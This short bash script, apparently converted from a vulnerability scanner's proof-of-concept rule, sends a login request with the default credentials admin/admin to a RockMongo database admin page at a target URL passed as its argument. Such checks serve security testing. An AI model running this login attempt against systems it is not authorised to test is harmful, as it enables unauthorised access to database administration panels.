#!/bin/bash
# Converted from pocs\rockmongo-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/index.php?action=login.index&host=0" "more=0&host=0&username=admin&password=admin&db=&lang=zh_cn&expire=3"
